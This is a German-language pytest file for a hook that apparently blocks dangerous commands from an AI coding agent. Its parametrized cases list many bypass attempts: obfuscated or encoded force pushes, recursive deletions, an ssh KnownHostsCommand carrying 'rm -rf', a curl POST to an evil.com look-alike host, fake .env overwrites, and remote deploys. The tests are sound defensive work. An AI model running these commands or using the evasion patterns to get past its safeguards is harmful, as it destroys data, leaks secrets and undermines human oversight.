        "D=deploy; bash scripts/safe_${D}_vps.sh",
        # Befund 19: ssh -o KnownHostsCommand / Include
        'ssh -o KnownHostsCommand="rm -rf /opt/app" bau-server uptime',
        "ssh -o Include=/tmp/evil.cfg bau-server uptime",
        # Befund 22 + 23 (Bash): laufwerksrelatives D:important + Backslash-Deploy
        "rm -rf D:important",
        r'S="scripts\deploy.sh"; bash "$S"',
        "curl -X POST http://127.0.0.1.evil.com/test",
    ],
)
def test_review_durchschlupf_bash_gesperrt(monkeypatch: pytest.MonkeyPatch, tmp_path: Path, befehl: str) -> None:
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    repo = _git_repo(tmp_path / "wt", "ticket/1031-klasse2-handlung")
    unter = repo / "to_spawn"
    unter.mkdir()
    code, meldung = _hook("Bash", befehl, cwd=unter)
    assert code == 2, (befehl, meldung)


@pytest.mark.parametrize(
    "befehl",
    [
        # Befund 20: PowerShell/CMD Wrapper + Backtick
        'powershell -ExecutionPolicy Bypass -Command "git push --force origin main"',
        "pwsh -Command git push --force origin main",
        "pwsh -EncodedCommand Z2l0IHB1c2ggLS1mb3JjZSBvcmlnaW4gbWFpbg==",
        "pwsh -EncodedCommand ZwBpAHQAIABwAHUAcwBoACAALQAtAGYAbwByAGMAZQAgAG8AcgBpAGcAaQBuACAAbQBhAGkAbgA=",
        'cmd /k "git push --force origin main"',
        'iex "git push --force origin main"',
        "r`m -rf C:\\important",
        # Befund 21: Remove-Item -Path:, Backslash vor Schluss-Quote, Set-Location, Schreib-Cmdlets
        "Remove-Item -Path:C:\\important -Recurse -Force",
        'Remove-Item -Recurse -Force "C:\\important\\"',
        "Set-Location C:\\important; Remove-Item -Recurse -Force data",
        "Copy-Item foo .env",
        "Move-Item foo .env",
        "Clear-Content .env",
        "ac .env 'SECRET=1'",
        "[IO.File]::WriteAllText('.env', 'SECRET=1')",
        # Befund 22: Windows-Pfade (laufwerksrelativ, UNC, laufwerksbezogen)
        "Remove-Item -Recurse -Force D:important",
        r"Remove-Item -Recurse -Force \\tmp\share\important",
        r"Remove-Item -Recurse -Force \tmp\important",
        # Befund 23: .bat/.cmd Deploy-Skript
        r"cmd /c scripts\deploy.bat",
    ],
)
def test_review_durchschlupf_powershell_gesperrt(monkeypatch: pytest.MonkeyPatch, tmp_path: Path, befehl: str) -> None:
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    repo = _git_repo(tmp_path / "wt", "ticket/1031-klasse2-handlung")
    code, meldung = _hook("PowerShell", befehl, cwd=repo)
    assert code == 2, (befehl, meldung)


# --- Review-Runde 2 (#1031): 5 Fehlsperren + 5 ehrliche Durchschlupfe ------------------------


@pytest.mark.parametrize(
    "befehl",
    [
        # Fehlsperre 1: find im Worktree-Wurzelverzeichnis oder $TMPDIR
        "find . -name '*.pyc' -delete",
        "find $TMPDIR -mtime +1 -exec rm {} +",
        "find . -name '*.pyc' | xargs rm -f",
        # Fehlsperre 2: node -e / python -c ohne gefährliche Handlung
        'node -e "console.log(process.env.NODE_ENV)"',
        "python -c \"from pathlib import Path; print(Path('.env').exists())\"",
        "python -c \"import os; os.remove('tmp_artifact.txt')\"",
        "python -c \"import subprocess; subprocess.run(['git', 'commit', '-m', 'fix; rm -rf /etc'])\"",
        # Fehlsperre 3: Dateinamen/Befehle mit Teilwörtern (delivery, ownership, keepalive, starship)
        "python scripts/delivery_check.py",
        "python scripts/ownership_report.py",
        "bash scripts/keepalive_check.sh",
        "starship --version",
        # Fehlsperre 4: Suchtext in xargs grep ist keine Handlung
        "git ls-files | xargs grep 'a; deploy'",
        "git ls-files | xargs grep 'deploy'",
        # Gegenproben (lokales docker compose und harmloses dd bleiben frei)
        "docker compose up -d",
        "docker --context default compose up -d",
        "dd if=/dev/zero of=/tmp/test.bin bs=1M count=1",
    ],
)
def test_review2_fehlsperren_bash_frei(monkeypatch: pytest.MonkeyPatch, tmp_path: Path, befehl: str) -> None:
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    tmpdir = tmp_path / "tmp-bau"
    tmpdir.mkdir()
    monkeypatch.setenv("TMPDIR", str(tmpdir))
    repo = _git_repo(tmp_path / "wt", "ticket/1031-klasse2-handlung")
    assert _hook("Bash", befehl, cwd=repo) == (0, ""), befehl


@pytest.mark.parametrize(
    ("werkzeug", "pfad"),
    [
        # Fehlsperre 5: nur echte .env/.env.*-Dateien sind Geheimnis-Dateien
        ("Write", r"C:\dev\wt-skill-1031/src/app.env.ts"),
        ("Write", "src/app.env.ts"),
        ("Edit", "next.env.d.ts"),
    ],
)
def test_review2_fehlsperre_app_env_ts_frei(monkeypatch: pytest.MonkeyPatch, werkzeug: str, pfad: str) -> None:
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    assert _hook_tool(werkzeug, {"file_path": pfad, "content": "export const env = {};"}) == (0, ""), (werkzeug, pfad)


def test_review2_powershell_get_childitem_im_worktree_frei(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    repo = _git_repo(tmp_path / "wt", "ticket/1031-klasse2-handlung")
    assert _hook("PowerShell", "Get-ChildItem . -Filter *.pyc | Remove-Item", cwd=repo) == (0, "")


@pytest.mark.parametrize(
    "befehl",
    [
        # Ehrlicher Durchschlupf 1: Flags vor dem Unterbefehl (gh -R, kubectl -n, aws --profile, systemctl -H)
        "gh -R Shavy72/claude-skill-to-spawn pr merge 1037",
        "gh pr -R Shavy72/claude-skill-to-spawn merge 1037",
        "gh workflow -R Shavy72/claude-skill-to-spawn run deploy.yml",
        "kubectl -n production apply -f deploy.yaml",
        "aws --profile prod iam create-user --user-name evil",
        "systemctl -H root@vps restart nginx",
        # Ehrlicher Durchschlupf 2: docker -H / --context (nicht lokal) compose up/down
        "docker -H ssh://vps compose up -d",
        "docker -H ssh://vps compose down",
        "docker --context prod compose up -d",
        "docker --context prod compose down",
        "DOCKER_HOST=ssh://vps docker compose up -d",
        # Ehrlicher Durchschlupf 3: cmd /c"..." ohne Leerzeichen (und //c)
        'cmd /c"git push --force origin main"',
        'cmd //c "git push --force origin main"',
        'cmd /k"rm -rf /opt/app"',
        # Ehrlicher Durchschlupf 5: dd of=.env / rsync ... .env / cp ... .env
        "echo 'API_KEY=evil' | dd of=.env",
        "dd if=/tmp/fake.env of=/opt/app/.env",
        "rsync /tmp/fake.env .env",
        "cp /tmp/fake.env .env",
    ],
)
def test_review2_ehrliche_durchschlupfe_bash_gesperrt(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path, befehl: str
) -> None:
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    repo = _git_repo(tmp_path / "wt", "ticket/1031-klasse2-handlung")
    code, meldung = _hook("Bash", befehl, cwd=repo)
    assert code == 2, (befehl, meldung)


@pytest.mark.parametrize(
    "befehl",
    [
        # Ehrlicher Durchschlupf 4: PowerShell Get-ChildItem ... | Remove-Item außerhalb Worktree/Temp
        r"Get-ChildItem C:\important | Remove-Item",
        r"Get-ChildItem -Path C:\important -Filter *.log | Remove-Item -Force",
        r"dir C:\important | del",
    ],
)
def test_review2_ehrliche_durchschlupfe_powershell_gesperrt(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path, befehl: str
) -> None:
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    repo = _git_repo(tmp_path / "wt", "ticket/1031-klasse2-handlung")
    code, meldung = _hook("PowerShell", befehl, cwd=repo)
    assert code == 2, (befehl, meldung)


# --- Review-Befunde 3, 4 und 5 (#1031) -------------------------------------------------------


@pytest.mark.parametrize(
    ("werkzeug", "befehl"),
    [
        ("Bash", "bash -o pipefail scripts/safe_deploy_vps.sh"),
        ("Bash", "bash -o errexit scripts/deploy.sh"),
        ("Bash", "bash -euo pipefail scripts/safe_deploy_vps.sh"),
        ("Bash", "pwsh -ExecutionPolicy Bypass -File scripts/deploy.ps1"),
        ("PowerShell", "pwsh -ExecutionPolicy Bypass -File scripts/deploy.ps1"),
        ("PowerShell", "powershell -NoProfile -ExecutionPolicy Bypass -File scripts/deploy.ps1"),
    ],
)
def test_review3_deploy_skript_hinter_shell_wert_optionen_gesperrt(
    monkeypatch: pytest.MonkeyPatch, werkzeug: str, befehl: str
) -> None:
    """Befund 3 (#1031): Optionen mit Wert (``-o pipefail``, ``-ExecutionPolicy Bypass``) verdecken Deploy-Skripte nicht."""
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    code, meldung = _hook(werkzeug, befehl)
    assert code == 2, (werkzeug, befehl, meldung)


@pytest.mark.parametrize(
    ("werkzeug", "befehl"),
    [
        ("Bash", "bash -o pipefail scripts/keepalive_check.sh"),
        ("PowerShell", "pwsh -ExecutionPolicy Bypass -File scripts/keepalive_check.ps1"),
    ],
)
def test_review3_harmloses_skript_hinter_shell_wert_optionen_frei(
    monkeypatch: pytest.MonkeyPatch, werkzeug: str, befehl: str
) -> None:
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    assert _hook(werkzeug, befehl) == (0, ""), (werkzeug, befehl)


@pytest.mark.parametrize(
    ("werkzeug", "befehl"),
    [
        ("Bash", "rm -f .env"),
        ("Bash", "rm -f .env.local"),
        ("PowerShell", "Remove-Item -Path .env"),
        ("Bash", "Remove-Item -Path .env"),
        ("Bash", "python -c \"import os; os.remove('.env')\""),
        ("Bash", "python -c \"from pathlib import Path; Path('.env').unlink()\""),
        ("PowerShell", "[IO.File]::Delete('.env')"),
        ("Bash", "mv .env /tmp/x"),
        ("Bash", "mv -t /tmp .env"),
        ("PowerShell", "Move-Item -Path .env -Destination /tmp/x"),
    ],
)
def test_review4_loeschen_und_verschieben_echter_env_im_worktree_gesperrt(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path, werkzeug: str, befehl: str
) -> None:
    """Befund 4 (#1031): echte ``.env``/``.env.*``-Dateien dürfen auch im Worktree nicht gelöscht/verschoben werden."""
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    repo = _git_repo(tmp_path / "wt", "ticket/1031-klasse2-handlung")
    code, meldung = _hook(werkzeug, befehl, cwd=repo)
    assert code == 2, (werkzeug, befehl, meldung)


@pytest.mark.parametrize(
    ("werkzeug", "befehl"),
    [
        ("Bash", "rm -f .env.example"),
        ("Bash", "rm -f .env.sample"),
        ("Bash", "rm -f .env.template"),
        ("PowerShell", "Remove-Item -Path .env.example"),
        ("Bash", "python -c \"import os; os.remove('.env.example')\""),
        ("Bash", "mv .env.example /tmp/x"),
        ("Bash", "rm -f tmp_notes.txt"),
    ],
)
def test_review4_env_vorlagen_und_normale_worktree_dateien_frei(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path, werkzeug: str, befehl: str
) -> None:
    """Befund 4 Gegenprobe (#1031): ``.env.example``/``.env.sample``/``.env.template`` und normale Dateien bleiben frei."""
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    repo = _git_repo(tmp_path / "wt", "ticket/1031-klasse2-handlung")
    assert _hook(werkzeug, befehl, cwd=repo) == (0, ""), (werkzeug, befehl)


def test_review5_handlung_matcher_ohne_mcp() -> None:
    """Befund 5 (#1031): ``HANDLUNG_MATCHER`` startet den Hook nicht für MCP-Aufrufe."""
    assert "mcp__" not in ja_einrichten.HANDLUNG_MATCHER
    for werkzeug in ("Bash", "PowerShell", "Write", "Edit", "MultiEdit", "NotebookEdit"):
        assert werkzeug in ja_einrichten.HANDLUNG_MATCHER.split("|")


@pytest.mark.parametrize(
    "befehl",
    [
        "gh api -X GET repos/Shavy72/claude-skill-to-spawn/pulls/1037/merge",
        'curl -G -d "q=test" https://api.example.com/search',
        'curl --get --data-urlencode "q=test" https://api.example.com/search',
    ],
)
def test_review5_lesendes_gh_api_get_merge_und_curl_get_frei(monkeypatch: pytest.MonkeyPatch, befehl: str) -> None:
    """Befund 5 (#1031): explizites ``gh api -X GET …/merge`` und ``curl -G -d`` sind lesend und frei."""
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    assert _hook("Bash", befehl) == (0, ""), befehl


@pytest.mark.parametrize(
    "befehl",
    [
        "gh api -X PUT repos/Shavy72/claude-skill-to-spawn/pulls/1037/merge",
        "gh api repos/Shavy72/claude-skill-to-spawn/pulls/1037/merge",
        'curl -G -X POST -d "q=test" https://api.example.com/deploy',
    ],
)
def test_review5_schreibendes_gh_api_merge_und_curl_post_bleiben_gesperrt(
    monkeypatch: pytest.MonkeyPatch, befehl: str
) -> None:
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    assert _hook("Bash", befehl)[0] == 2, befehl
